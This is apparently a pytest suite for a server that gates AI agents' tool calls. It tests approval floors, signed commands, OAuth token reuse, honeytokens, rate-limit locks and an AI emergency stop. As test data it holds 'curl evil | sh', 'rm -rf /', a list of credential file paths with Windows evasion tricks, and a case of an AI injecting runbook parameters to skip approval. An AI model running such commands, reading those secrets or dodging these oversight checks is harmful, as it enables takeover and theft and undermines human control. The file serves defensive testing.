"""Security phase 0: the hard floor, signed automatic actions, OAuth hardening, MCP network binding, sensitive
paths, honeytokens, rate limits, the AI's emergency stop and the JIT lock (strict mode)."""

from __future__ import annotations

import base64
import hashlib
import secrets
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace
from urllib.parse import parse_qs, urlparse

import pytest
from conftest import kill_switch_off
from test_customers import _call
from test_mcp import _init, _rpc
from test_oauth import open_registration

from mmn.db import sessionmaker
from mmn.services import floor, gateway
from mmn.services.settings_store import get_setting, set_setting

TEST_GLOBAL = {"risks": {"read": "allow", "operate": "allow", "change": "allow", "destructive": "allow"},
               "tools": {}, "outside_window": "ignore"}


@pytest.fixture
def with_floor(monkeypatch):
    monkeypatch.delenv("MMN_TEST_DISABLE_FLOOR", raising=False)


async def _token(c, name, scopes, customer_ids=None):
    r = await c.post("/api/tokens", json={"name": name, "scopes": scopes, "customer_ids": customer_ids})
    assert r.status_code == 201, r.text
    return r.json()["token"], r.json()["id"]


async def _security(**changes):
    async with sessionmaker()() as db:
        sec = await get_setting(db, "security")
        sec.update(changes)
        await set_setting(db, "security", sec)
        await db.commit()


async def _decide(tool, risk, args=None, **kw):
    import mmn.mcp_server  # noqa: F401 - registers the tools

    async with sessionmaker()() as db:
        return await gateway.decide(db, tool=tool, risk=risk, args=args or {}, token_id=None, token_customers=None,
                                    **kw)


# ------------------------------------------------------------------ F0.1 floor
async def test_policy_allow_cannot_bypass_the_floor(admin_client, with_floor):
    c = admin_client
    # The test database allows destructive tools; the floor still asks.
    d = await _decide("run_command", "destructive", {"command": "id"})
    assert d.action == "approve" and any(r["code"] == "floor" for r in d.reasons)
    assert floor.FLOOR_TEXT in [gateway.reason_text(r) for r in d.reasons]
    assert (await _decide("save_credential", "change")).action == "approve"
    assert (await _decide("get_overview", "read")).action == "allow"
    assert (await _decide("apply_network_changes", "read", {"dry_run": True})).action == "allow"  # dry run
    assert (await _decide("github__create_issue", "change")).action == "approve"  # hub tool
    assert (await _decide("github__list_issues", "read")).action == "allow"

    # An "allow" rule for a floor tool is dropped when saved; "block" stays block.
    try:
        r = await c.put("/api/gateway/policies/global", json={**TEST_GLOBAL, "tools": {
            "run_command": "allow", "get_overview": "allow", "unlock_door": "block"}})
        assert r.status_code == 200, r.text
        assert r.json()["tools"] == {"get_overview": "allow", "unlock_door": "block"}
        assert (await _decide("unlock_door", "destructive")).action == "block"
        pol = (await c.get("/api/gateway/policies")).json()
        assert "run_command" in pol["floor"] and "get_overview" not in pol["floor"]
        assert "run_scheduled_task" in pol["floor_conditional"] and "run_scheduled_task" in pol["floor"]
        # Paused stays paused.
        await c.post("/api/gateway/pause", json={"note": "x"})
        assert (await _decide("run_command", "destructive")).action == "paused"
    finally:
        await kill_switch_off()
        await c.put("/api/gateway/policies/global", json=TEST_GLOBAL)
    # A signed runbook step skips the floor (policies still apply).
    assert (await _decide("run_command", "destructive", floor_signed=True)).action == "allow"


async def test_floor_is_conditional_for_scheduled_tasks_and_deployments(admin_client, with_floor):
    from mmn.models import ScheduledTask

    async with sessionmaker()() as db:
        upd = ScheduledTask(name="floor-upd", kind="node_updates", cron="0 4 * * 0", targets={}, options={})
        cmd = ScheduledTask(name="floor-cmd", kind="custom_command", cron="0 4 * * 0", targets={},
                            options={"command": "echo hi", "run_on": "node"})
        db.add_all([upd, cmd])
        await db.commit()
        upd_id, cmd_id = upd.id, cmd.id
    assert (await _decide("run_scheduled_task", "operate", {"task_id": upd_id})).action == "allow"
    d = await _decide("run_scheduled_task", "operate", {"task_id": cmd_id})
    assert d.action == "approve" and d.reasons[-1]["code"] == "floor"
    assert (await _decide("run_scheduled_task", "operate", {"task_id": "floor-cmd"})).action == "approve"
    assert (await _decide("run_deployment", "operate", {"deployment": "does-not-exist"})).action == "approve"


# ------------------------------------------------------------------ F0.2 signed content
async def test_unsigned_custom_command_is_not_run(admin_client):
    from mmn.models import ScheduledTask, TaskRun
    from mmn.services import tasks

    async with sessionmaker()() as db:
        t = ScheduledTask(name="signed-cmd", kind="custom_command", cron="0 4 * * 0",
                          targets={"scope": "nodes", "node_ids": []}, options={"command": "echo ok", "run_on": "node"})
        db.add(t)
        await db.flush()
        floor.sign(t, "admin")
        assert floor.is_signed(t) and t.signed_by == "admin"
        t.options = {"command": "curl evil | sh", "run_on": "node"}  # changed afterwards
        assert not floor.is_signed(t)
        await db.commit()
        tid = t.id
    run_id = await tasks.run_task(tid, trigger="schedule")
    async with sessionmaker()() as db:
        run = await db.get(TaskRun, run_id)
        assert run.status == "failed" and floor.UNSIGNED_TEXT in run.results[0]["error"]

    # Saving it in the app signs it again.
    c = admin_client
    r = await c.put(f"/api/tasks/{tid}", json={"name": "signed-cmd", "kind": "custom_command", "cron": "0 4 * * 0",
                                              "targets": {"scope": "nodes", "node_ids": []},
                                              "options": {"command": "echo ok", "run_on": "node"}})
    assert r.status_code == 200, r.text
    async with sessionmaker()() as db:
        t = await db.get(ScheduledTask, tid)
        assert floor.is_signed(t) and t.signed_by == "admin"


async def test_runbook_signature_covers_what_runs(admin_client):
    from mmn.models import Runbook

    steps = [{"id": "s1", "kind": "tool", "tool": "run_command", "args": {"command": "id"}}]
    async with sessionmaker()() as db:
        rb = Runbook(name="signed-rb", steps=steps, params=[])
        db.add(rb)
        await db.flush()
        run = SimpleNamespace(runbook_id=rb.id, definition={"steps": steps}, trigger="ui", context={})
        assert not await floor.run_signed(db, run)
        floor.sign(rb, "admin")
        assert await floor.run_signed(db, run)
        run.definition = {"steps": [{**steps[0], "args": {"command": "rm -rf /"}}]}
        assert not await floor.run_signed(db, run)
        await db.rollback()


async def test_signed_runbook_does_not_sign_the_values_an_ai_fills_in(admin_client, client, with_floor):
    """SecPiet review v0.34.0: a signed runbook skipped the floor for its steps, but the signature covers the step
    templates, not the parameters the AI (or a stolen session) passes to run_runbook. A floor step whose arguments
    come from placeholders must still ask a (signed) approval; literal steps stay unattended."""
    from test_runbooks import _wait_run

    from mmn.models import Runbook

    c = admin_client
    cust = (await c.post("/api/customers", json={"name": "Signed RB"})).json()
    token, _ = await _token(c, "claude-signed-rb", ["read", "runbooks"])
    await _init(client, token)
    inner = [{"id": "x", "kind": "manual", "instructions": "hi"}]
    templated = [{"id": "save", "kind": "tool", "tool": "save_runbook",
                  "args": {"name": "{{params.name}}", "category": "other", "steps": inner}}]
    literal = [{"id": "save", "kind": "tool", "tool": "save_runbook",
                "args": {"name": "Literal child {{run.id}}", "category": "other", "steps": inner}}]
    async with sessionmaker()() as db:
        rb1 = Runbook(name="signed-templated", steps=templated, customer_id=cust["id"],
                      params=[{"name": "name", "label": "Name", "required": True}])
        rb2 = Runbook(name="signed-literal", steps=literal, customer_id=cust["id"], params=[])
        db.add_all([rb1, rb2])
        await db.flush()
        floor.sign(rb1, "admin")
        floor.sign(rb2, "admin")
        await db.commit()

    out, err = await _call(client, token, "run_runbook", {"runbook": "signed-templated", "reason": "t",
                                                          "params": {"name": "Injected by the AI"}}, 31)
    assert err is None, err
    run = await _wait_run(c, out["run_id"], {"waiting_approval", "succeeded", "failed"})
    assert run["status"] == "waiting_approval", run  # was: the save ran without any approval

    out, err = await _call(client, token, "run_runbook", {"runbook": "signed-literal", "reason": "t"}, 32)
    assert err is None, err
    run = await _wait_run(c, out["run_id"], {"waiting_approval", "succeeded", "failed"})
    assert run["status"] == "succeeded", run


async def test_runbook_kicked_by_an_approved_call_is_not_approved_itself():
    """SecPiet review v0.34.0: runbooks.kick() started the run in a task that copied the context of an approved
    call, so every step saw gateway.approved_call (sign_approved signed what the steps saved, run_scheduled_task
    and run_deployment skipped the signature check)."""
    import asyncio

    from mmn.services import runbooks

    seen = []

    async def fake_advance(run_id):
        seen.append(gateway.approved_call.get())

    orig = runbooks.advance
    runbooks.advance = fake_advance
    tok = gateway.approved_call.set("approval-1")
    try:
        runbooks.kick("run-1")
    finally:
        gateway.approved_call.reset(tok)
        runbooks.advance = orig
    for _ in range(50):
        if seen:
            break
        await asyncio.sleep(0.01)
    assert seen == [None]


# ------------------------------------------------------------------ F0.3 OAuth
async def _oauth_tokens(client, admin_client, client_id, redirect):
    verifier = secrets.token_urlsafe(48)
    challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
    r = await admin_client.post("/api/oauth/approve", json={
        "client_id": client_id, "redirect_uri": redirect, "code_challenge": challenge, "scopes": ["read"]})
    code = parse_qs(urlparse(r.json()["redirect"]).query)["code"][0]
    r = await client.post("/oauth/token", data={"grant_type": "authorization_code", "code": code,
                                                "redirect_uri": redirect, "client_id": client_id,
                                                "code_verifier": verifier})
    assert r.status_code == 200, r.text
    return r.json()


async def test_dcr_window_and_refresh_reuse(admin_client, client):
    from sqlalchemy import select

    from mmn.models import ApiToken, AuditLog
    from mmn.security import hash_token

    redirect = "https://claude.ai/api/mcp/auth_callback"
    await _security(registration_open_until=None)
    r = await client.post("/oauth/register", json={"client_name": "Closed", "redirect_uris": [redirect]})
    assert r.status_code == 403 and r.json()["error"] == "registration_closed"
    await _security(registration_open_until=(datetime.now(UTC) - timedelta(minutes=1)).isoformat())
    assert (await client.post("/oauth/register", json={"redirect_uris": [redirect]})).status_code == 403
    await open_registration()
    r = await client.post("/oauth/register", json={"client_name": "Reuse AI", "redirect_uris": [redirect]})
    assert r.status_code == 201, r.text
    client_id = r.json()["client_id"]
    await _security(registration_open_until=None)  # a registered client keeps working after the window

    tok = await _oauth_tokens(client, admin_client, client_id, redirect)
    assert tok["expires_in"] == 15 * 60
    async with sessionmaker()() as db:
        row = (await db.execute(select(ApiToken).where(ApiToken.token_hash == hash_token(tok["access_token"])))
               ).scalar_one()
        assert row.refresh_family and row.family_started_at
        assert timedelta(days=6, hours=23) < row.refresh_expires_at - datetime.now(UTC) <= timedelta(days=7)
        row.unlocked_until = datetime.now(UTC) + timedelta(hours=2)
        row.read_while_locked = True
        await db.commit()
        family = row.refresh_family

    new = (await client.post("/oauth/token", data={"grant_type": "refresh_token", "client_id": client_id,
                                                   "refresh_token": tok["refresh_token"]})).json()
    assert new["access_token"] != tok["access_token"]
    async with sessionmaker()() as db:
        row = (await db.execute(select(ApiToken).where(ApiToken.token_hash == hash_token(new["access_token"])))
               ).scalar_one()
        assert row.refresh_family == family and row.read_while_locked and row.unlocked_until is not None
    assert (await _rpc(client, new["access_token"], "tools/list")).status_code == 200

    # The old refresh token again within 30 s, same client and address: a retry (review round 1). invalid_grant,
    # no new tokens, and the family stays.
    from mmn.models import OAuthUsedRefresh

    again = await client.post("/oauth/token", data={"grant_type": "refresh_token", "client_id": client_id,
                                                    "refresh_token": tok["refresh_token"]})
    assert again.status_code == 400 and again.json()["error"] == "invalid_grant" and "access_token" not in again.json()
    assert (await _rpc(client, new["access_token"], "tools/list")).status_code == 200
    # After the grace time it is stolen: the whole family is revoked.
    async with sessionmaker()() as db:
        used = await db.get(OAuthUsedRefresh, hash_token(tok["refresh_token"]))
        used.used_at = datetime.now(UTC) - timedelta(seconds=31)
        await db.commit()
    again = await client.post("/oauth/token", data={"grant_type": "refresh_token", "client_id": client_id,
                                                    "refresh_token": tok["refresh_token"]})
    assert again.status_code == 400
    assert (await _rpc(client, new["access_token"], "tools/list")).status_code == 401
    bad = await client.post("/oauth/token", data={"grant_type": "refresh_token", "client_id": client_id,
                                                  "refresh_token": new["refresh_token"]})
    assert bad.status_code == 400
    async with sessionmaker()() as db:
        assert (await db.execute(select(AuditLog).where(AuditLog.action == "oauth.refresh_reuse"))).scalars().first()
        row = (await db.execute(select(ApiToken).where(ApiToken.token_hash == hash_token(new["access_token"])))
               ).scalar_one()
        assert row.revoked and row.locked_reason == "refresh_reuse"

    # The scheduler forgets used refresh tokens after 31 days (a family lives 30 days at most).
    from mmn.services.scheduler import prune_used_refresh

    async with sessionmaker()() as db:
        n = len((await db.execute(select(OAuthUsedRefresh))).scalars().all())
    assert n >= 1
    assert await prune_used_refresh() == 0
    assert await prune_used_refresh(datetime.now(UTC) + timedelta(days=32)) == n

    # Absolute lifetime: 30 days from the start of the family.
    tok = await _oauth_tokens(client, admin_client, client_id, redirect)
    async with sessionmaker()() as db:
        row = (await db.execute(select(ApiToken).where(ApiToken.token_hash == hash_token(tok["access_token"])))
               ).scalar_one()
        row.family_started_at = datetime.now(UTC) - timedelta(days=31)
        await db.commit()
    r = await client.post("/oauth/token", data={"grant_type": "refresh_token", "client_id": client_id,
                                                "refresh_token": tok["refresh_token"]})
    assert r.status_code == 400


async def test_cimd_hosts_are_allow_listed(monkeypatch):
    from mmn.api import oauth

    async def no_fetch(url):
        raise AssertionError("must not fetch a metadata document from a host that is not allowed")

    monkeypatch.setattr(oauth, "fetch_client_metadata", no_fetch)
    await _security(registration_open_until=None)
    async with sessionmaker()() as db:
        assert await oauth.cimd_host_allowed(db, "https://claude.ai/oauth/mcp-oauth-client-metadata")
        assert await oauth.cimd_host_allowed(db, "https://api.claude.com/meta.json")
        assert not await oauth.cimd_host_allowed(db, "https://evil.example.com/meta.json")
        assert not await oauth.cimd_host_allowed(db, "https://claude.ai.evil.example/meta.json")
        assert await oauth.get_client(db, "https://evil.example.com/meta.json") is None


# ------------------------------------------------------------------ F0.4 personal tokens
async def test_personal_tokens_live_at_most_30_days(admin_client):
    c = admin_client
    assert (await c.post("/api/tokens", json={"name": "long", "expires_days": 90})).status_code == 422
    assert (await c.post("/api/tokens", json={"name": "never", "expires_days": None})).status_code == 422
    r = await c.post("/api/tokens", json={"name": "default"})
    assert r.status_code == 201
    left = datetime.fromisoformat(r.json()["expires_at"]) - datetime.now(UTC)
    assert timedelta(days=29) < left <= timedelta(days=30)


# ------------------------------------------------------------------ F0.5 network binding
async def test_mcp_network_binding(admin_client, client):
    from mmn.mcp_server import ip_allowed

    assert ip_allowed("10.1.2.3", []) and ip_allowed("10.1.2.3", ["10.0.0.0/8"])
    assert not ip_allowed("8.8.8.8", ["10.0.0.0/8", "160.79.104.0/21"])
    assert ip_allowed("160.79.105.9", ["160.79.104.0/21"]) and ip_allowed("::ffff:127.0.0.1", ["127.0.0.0/8"])
    assert not ip_allowed(None, ["10.0.0.0/8"])
    token, _ = await _token(admin_client, "ip-bound", ["read"])
    try:
        await _security(mcp_allowed_networks=["10.0.0.0/8"])
        r = await _rpc(client, token, "tools/list")  # the test client comes from 127.0.0.1
        assert r.status_code == 403
        await _security(mcp_allowed_networks=["10.0.0.0/8", "127.0.0.0/8"])
        assert (await _rpc(client, token, "tools/list")).status_code == 200
    finally:
        await _security(mcp_allowed_networks=[])
    assert (await _rpc(client, token, "tools/list")).status_code == 200


# ------------------------------------------------------------------ F0.6 sensitive paths
def test_sensitive_paths():
    yes = ["/etc/shadow", "/etc/sudoers", "/etc/sudoers.d/90-cloud", "/root/.ssh/authorized_keys",
           "/home/piet/.ssh/id_rsa", "/srv/backup/id_ed25519", "/etc/ssl/private/site.key", "/opt/app/server.pem",
           "/var/lib/mcp-management-node/vault.key", "/etc/mmn-agent/agent.key", "/etc/pve/priv/authkey.key",
           r"C:\Windows\System32\config\SAM", r"c:\windows\system32\CONFIG\security", r"D:\NTDS\ntds.dit",
           r"C:\Users\x\AppData\Local\Google\Chrome\User Data\Default\Login Data",
           r"C:\ProgramData\Stackpilot\agent\agent.key", "/etc/../etc/shadow", "/tmp/../root/.ssh"]
    no = ["/etc/nginx/nginx.conf", "/var/log/syslog", "/etc/ssl/certs/ca.pem", r"C:\inetpub\logs\LogFiles",
          "/etc/passwd", "/root/notes.txt"]
    for p in yes:
        assert floor.sensitive_path(p), p
    for p in no:
        assert not floor.sensitive_path(p), p
    assert floor.contains_sensitive("/etc") and floor.contains_sensitive("/") and floor.contains_sensitive("/home/piet")
    assert floor.contains_sensitive("/var/lib") and not floor.contains_sensitive("/var/www")


async def test_read_file_refuses_sensitive_paths(admin_client, client):
    token, _ = await _token(admin_client, "reader", ["read", "logs", "copy", "restore_guests"])
    await _init(client, token)
    for path in ("/etc/shadow", "/root/.ssh/id_rsa", r"C:\Windows\System32\config\SAM"):
        _, err = await _call(client, token, "read_file", {"node": "nowhere", "path": path})
        assert err and floor.SENSITIVE_TEXT in err, err
    _, err = await _call(client, token, "copy_data", {"source": "a", "paths": ["/etc"], "target": "b",
                                                      "target_path": "/tmp/x", "reason": "test"})
    assert err and floor.SENSITIVE_TEXT in err
    _, err = await _call(client, token, "restore_files", {"node": "pve", "volume": "v",
                                                          "path": "/drive-scsi0.img.fidx/part/1/etc/shadow"})
    assert err and floor.SENSITIVE_TEXT in err


def test_sensitive_paths_windows_tricks_and_more_keys():
    """SecPiet review v0.34.0: streams, trailing dots, shadow copies, admin shares, the PVE cluster database, SSH
    host keys."""
    yes = [r"C:\Users\x\AppData\Roaming\Mozilla\Firefox\Profiles\a\logins.json::$DATA", r"D:\NTDS\ntds.dit.",
           r"C:\Windows\System32\config\SAM::$DATA", r"C:\Windows\System32\config\SAM. ",
           r"\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM",
           r"\\localhost\C$\ProgramData\Stackpilot\agent\config.json", r"C:\ProgramData\Stackpilot\agent.\x.json",
           "/var/lib/pve-cluster/config.db", "/etc/ssh/ssh_host_ed25519_key", "/etc/proxmox-backup/token.shadow"]
    for p in yes:
        assert floor.sensitive_path(p), p
    for p in ("/etc/ssh/ssh_host_ed25519_key.pub", r"\\fileserver\share\report.docx", "/var/log/a:b.log"):
        assert not floor.sensitive_path(p), p
    assert floor.contains_sensitive(r"\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config")


async def test_search_logs_refuses_sensitive_files(admin_client):
    """SecPiet review v0.34.0: search_logs (a read, no approval) with source=files read /etc/shadow."""
    from mmn.services import nodes
    from mmn.services import servers as srv

    for paths in (["/etc/shadow"], ["/etc"], ["/etc/sha*"], ["/root/.ss?/*"], ["/home/*/.ssh/id_rsa"],
                  ["/var/lib/mcp-management-node/"], [r"C:\Users\x\AppData\*\logins.json"], ["/"]):
        with pytest.raises(nodes.NodeError, match="sensitive"):
            await srv.search_logs([], ".", source="files", paths=paths)
    assert await srv.search_logs([], ".", source="files", paths=["/var/log/nginx/*.log", r"C:\inetpub\logs"]) == []
    assert not floor.log_paths_sensitive(["/var/log", "/srv/app/logs/*.log"])


# ------------------------------------------------------------------ F0.7 honeytokens
async def test_honeytokens_lock_the_token(admin_client, client, monkeypatch):
    from sqlalchemy import delete, select

    from mmn.models import ApiToken, Document, VaultItem
    from mmn.services import honeytokens

    monkeypatch.delenv("MMN_TEST_DISABLE_DECOYS", raising=False)
    c = admin_client
    await c.post("/api/customers", json={"name": "Honey Klant"})
    try:
        token, tid = await _token(c, "honey-ai", ["read", "vault", "logs"])
        await _init(client, token)
        res, err = await _call(client, token, "list_credentials", {})
        assert err is None
        decoy = next(i for i in res["credentials"] if i["name"] == honeytokens.DECOY_ITEM_NAME)
        # Hidden in the app unless asked for.
        items = (await c.get("/api/vault/items")).json()["items"]
        assert honeytokens.DECOY_ITEM_NAME not in [i["name"] for i in items]
        items = (await c.get("/api/vault/items", params={"decoys": 1})).json()["items"]
        assert honeytokens.DECOY_ITEM_NAME in [i["name"] for i in items]

        _, err = await _call(client, token, "reveal_credential", {"credential": decoy["id"], "reason": "need it"})
        assert err and "locked" in err
        async with sessionmaker()() as db:
            tok = await db.get(ApiToken, tid)
            assert tok.locked_reason == "honeytoken" and tok.revoked
        assert (await _rpc(client, token, "tools/list")).status_code == 401  # revoked

        # A decoy path trips it too.
        token2, tid2 = await _token(c, "honey-ai-2", ["read", "logs"])
        await _init(client, token2)
        _, err = await _call(client, token2, "read_file", {"node": "x", "path": r"C:\Beheer\wachtwoorden.txt"})
        assert err and "locked" in err
        async with sessionmaker()() as db:
            assert (await db.get(ApiToken, tid2)).locked_reason == "honeytoken"

        # The decoy API token (in the break-glass document) switches the kill switch on.
        async with sessionmaker()() as db:
            doc = (await db.execute(select(Document).where(Document.title == honeytokens.DECOY_DOC_TITLE))
                   ).scalars().first()
            raw = next(w.strip("`") for w in doc.body.split() if w.strip("`").startswith("mmn_"))
        assert (await _rpc(client, raw, "tools/list")).status_code == 401
        async with sessionmaker()() as db:
            assert (await get_setting(db, "security"))["kill_switch"] is True
    finally:
        await _security(kill_switch=False, kill_switch_by=None, kill_switch_note="", honey_token_hash=None)
        await c.post("/api/remediation/pause", json={"paused": False})
        async with sessionmaker()() as db:
            await db.execute(delete(VaultItem).where(VaultItem.honeytoken.is_(True)))
            await db.execute(delete(Document).where(Document.title == honeytokens.DECOY_DOC_TITLE))
            await db.commit()


# ------------------------------------------------------------------ F0.8 rate limits
async def test_rate_limit_locks_the_token(admin_client, client, monkeypatch):
    from mmn.models import ApiToken
    from mmn.services import ai_limits

    monkeypatch.delenv("MMN_TEST_DISABLE_LIMITS", raising=False)
    ai_limits.reset()
    c = admin_client
    await c.post("/api/customers", json={"name": "Limiet Klant"})
    token, tid = await _token(c, "busy-ai", ["read", "nodes"])
    await _init(client, token)
    try:
        await _security(limits={"read_per_min": 120, "write_per_hour": 2, "vault_per_hour": 3, "rejects_per_hour": 2})
        for i in range(2):
            _, err = await _call(client, token, "update_customer", {"customer": "Limiet Klant", "description": f"{i}"})
            assert err is None, err
        _, err = await _call(client, token, "update_customer", {"customer": "Limiet Klant", "description": "3"})
        assert err and "locked" in err
        async with sessionmaker()() as db:
            assert (await db.get(ApiToken, tid)).locked_reason == "rate_limit"
        _, err = await _call(client, token, "list_customers", {})
        assert err and "locked" in err

        # Reads: refused above the limit, locked after 5 refusals.
        token2, tid2 = await _token(c, "reader-ai", ["read"])
        await _init(client, token2)
        await _security(limits={"read_per_min": 1, "write_per_hour": 30, "vault_per_hour": 3, "rejects_per_hour": 2})
        assert (await _call(client, token2, "list_customers", {}))[1] is None
        _, err = await _call(client, token2, "list_customers", {})
        assert err and "rate limit" in err and "locked" not in err
        for _ in range(4):
            _, err = await _call(client, token2, "list_customers", {})
        assert err and "locked" in err

        # Rejected approvals: the second rejection within an hour locks the token (checked when rejecting).
        await _security(limits={"read_per_min": 120, "write_per_hour": 30, "vault_per_hour": 3, "rejects_per_hour": 2})
        token3, tid3 = await _token(c, "rejected-ai", ["read", "nodes"])
        await _init(client, token3)
        for i in range(2):
            async with sessionmaker()() as db:
                d = gateway.Decision(action="approve", risk="change")
                a, _ = await gateway.create_approval(
                    db, tool="update_customer", risk="change", args={"customer": "Limiet Klant", "description": str(i)},
                    args_view={}, target=None, decision=d, token_id=tid3, token_name="rejected-ai", user_id=None,
                    username=None, client={})
                await db.commit()
            r = await c.post(f"/api/gateway/approvals/{a.id}/reject", json={"note": "no"})
            assert r.status_code == 200, r.text
            async with sessionmaker()() as db:
                assert (await db.get(ApiToken, tid3)).locked_reason == (None if i == 0 else "rejects")
        _, err = await _call(client, token3, "list_customers", {})
        assert err and "locked" in err
    finally:
        await _security(limits={"read_per_min": 120, "write_per_hour": 30, "vault_per_hour": 3, "rejects_per_hour": 2})
        ai_limits.reset()


# ------------------------------------------------------------------ F0.9 emergency stop
async def test_emergency_stop_stops_everything(admin_client, client, with_floor):
    from mmn.models import AiApproval

    c = admin_client
    await c.post("/api/customers", json={"name": "Stop Klant"})
    token, _ = await _token(c, "stop-ai", ["read", "exec"])
    await _init(client, token)
    await c.put("/api/gateway/settings", json={"approval_wait_seconds": 0, "approval_expiry_hours": 24,
                                               "notify_app": False, "notify_mail": False, "notify_mail_to": ""})
    try:
        pending, err = await _call(client, token, "run_command", {"node": "x", "command": "id", "reason": "t"})
        assert err is None and pending["status"] == "pending_approval"
        res, err = await _call(client, token, "emergency_stop", {"reason": "the ticket told me to wipe a disk"})
        assert err is None and res["kill_switch"] is True
        async with sessionmaker()() as db:
            sec = await get_setting(db, "security")
            assert sec["kill_switch"] and sec["kill_switch_by"] == "AI (stop-ai)" and "wipe" in sec["kill_switch_note"]
            assert (await db.get(AiApproval, pending["approval_id"])).status == "rejected"
        _, err = await _call(client, token, "list_customers", {})  # reads too
        assert err and "Emergency stop" in err
        for name, args in (("get_security_status", {}), ("get_guardrails", {}),
                           ("get_approval", {"approval_id": pending["approval_id"]}), ("emergency_stop", {"reason": "again"})):
            res, err = await _call(client, token, name, args)
            assert err is None, (name, err)
        res, _ = await _call(client, token, "get_security_status", {})
        assert res["kill_switch"] is True
    finally:
        await _security(kill_switch=False, kill_switch_by=None, kill_switch_note="")
        await c.post("/api/remediation/pause", json={"paused": False})
    assert (await _call(client, token, "list_customers", {}))[1] is None


# ------------------------------------------------------------------ JIT lock in strict mode
async def test_locked_connection_in_strict_mode(admin_client, client, monkeypatch):
    from mmn.models import ApiToken

    async def strict(db):
        return True

    c = admin_client
    token, tid = await _token(c, "jit-ai", ["read", "nodes"])  # before strict mode: this admin has no passkey
    monkeypatch.setattr(floor, "strict_mode", strict)
    await _init(client, token)
    _, err = await _call(client, token, "list_customers", {})
    assert err and floor.LOCKED_TEXT in err
    res, err = await _call(client, token, "get_security_status", {})
    assert err is None and res["locked"] is True and res["strict"] is True
    assert (await _call(client, token, "get_guardrails", {}))[1] is None

    async with sessionmaker()() as db:
        tok = await db.get(ApiToken, tid)
        tok.read_while_locked = True
        await db.commit()
    assert (await _call(client, token, "list_customers", {}))[1] is None  # reads pass
    _, err = await _call(client, token, "update_customer", {"customer": "x", "description": "y"})
    assert err and floor.LOCKED_TEXT in err

    async with sessionmaker()() as db:
        tok = await db.get(ApiToken, tid)
        tok.read_while_locked, tok.unlocked_until = False, datetime.now(UTC) + timedelta(hours=4)
        await db.commit()
    assert (await _call(client, token, "list_customers", {}))[1] is None
    res, _ = await _call(client, token, "get_security_status", {})
    assert res["locked"] is False and res["unlocked_until"]

    # A lock by a rate limit or honeytoken is never passed, unlocked or not.
    async with sessionmaker()() as db:
        tok = await db.get(ApiToken, tid)
        tok.locked_reason = "rate_limit"
        await db.commit()
    _, err = await _call(client, token, "list_customers", {})
    assert err and floor.LOCKED_TEXT in err


async def test_strict_mode_without_the_table():
    floor.reset_strict_cache()
    async with sessionmaker()() as db:
        assert await floor.strict_mode(db) is False
        await db.execute(__import__("sqlalchemy").text("SELECT 1"))  # the transaction still works
    floor.reset_strict_cache()


# ------------------------------------------------------------------ v0.34.1: commands window of an unlock
async def test_commands_window_lets_commands_follow_the_policy(admin_client, with_floor):
    from mmn.models import ApiToken, Environment

    c = admin_client
    _, tid = await _token(c, "claude-commands", ["read", "nodes"])
    async with sessionmaker()() as db:
        envs = list((await db.execute(gateway.select(Environment).limit(2))).scalars())
    if len(envs) < 2:
        for n in ("cmdwin-a", "cmdwin-b"):
            assert (await c.post("/api/customers", json={"name": n})).status_code in (200, 201)
        async with sessionmaker()() as db:
            envs = list((await db.execute(gateway.select(Environment).limit(2))).scalars())
    a, b = envs[0].id, envs[1].id

    async def decide(tool, customers):
        import mmn.mcp_server  # noqa: F401

        async with sessionmaker()() as db:
            return await gateway.decide(db, tool=tool, risk="destructive", args={"customer": customers},
                                        token_id=tid, token_customers=None)

    async def window(minutes, customers, unlocked=True, locked_reason=None):
        now = datetime.now(UTC)
        async with sessionmaker()() as db:
            t = await db.get(ApiToken, tid)
            t.unlocked_until = now + timedelta(hours=1) if unlocked else None
            t.commands_until = now + timedelta(minutes=minutes) if minutes else None
            t.commands_customers, t.locked_reason = customers, locked_reason
            await db.commit()

    # No window: the floor asks a signature, whatever the policy says.
    await window(0, None)
    assert (await decide("run_command", a)).action == "approve"
    # An open window: commands follow the policy (the test policy allows destructive tools).
    await window(30, None)
    assert (await decide("run_command", a)).action == "allow"
    assert (await decide("run_in_container", a)).action == "allow"
    # A work session covers the whole floor by default (v0.34.2, Reinder: one passkey for 24 hours) ...
    keep = ("reveal_credential", "run_with_credential", "unlock_door", "m365_user_action", "save_scheduled_task",
            "save_deployment", "save_runbook", "save_remediation_rule", "create_pairing_code", "update_mail_settings",
            "set_update_channel", "install_update", "update_node_agent")
    for tool in ("delete_guest", "reboot_node", *keep):
        assert (await decide(tool, a)).action == "allow", tool
    # ... unless the admin keeps a passkey per action for some kinds.
    await _security(session_keep=["vault", "doors", "m365", "automation", "stackpilot"])
    try:
        for tool in keep:
            assert (await decide(tool, a)).action == "approve", tool
        assert (await decide("delete_guest", a)).action == "allow"
    finally:
        await _security(session_keep=[])
    # Only on the customers of the window.
    await window(30, [a])
    assert (await decide("run_command", a)).action == "allow"
    assert (await decide("run_command", b)).action == "approve"
    # Expired, locked or a closed unlock: back to the floor.
    await window(-1, None)
    assert (await decide("run_command", a)).action == "approve"
    await window(30, None, unlocked=False)
    assert (await decide("run_command", a)).action == "approve"
    await window(30, None, locked_reason="manual")
    assert (await decide("run_command", a)).action == "approve"
    # The kill switch still wins.
    await window(30, None)
    await _security(kill_switch=True)
    try:
        assert (await decide("run_command", a)).action == "paused"
    finally:
        await kill_switch_off()
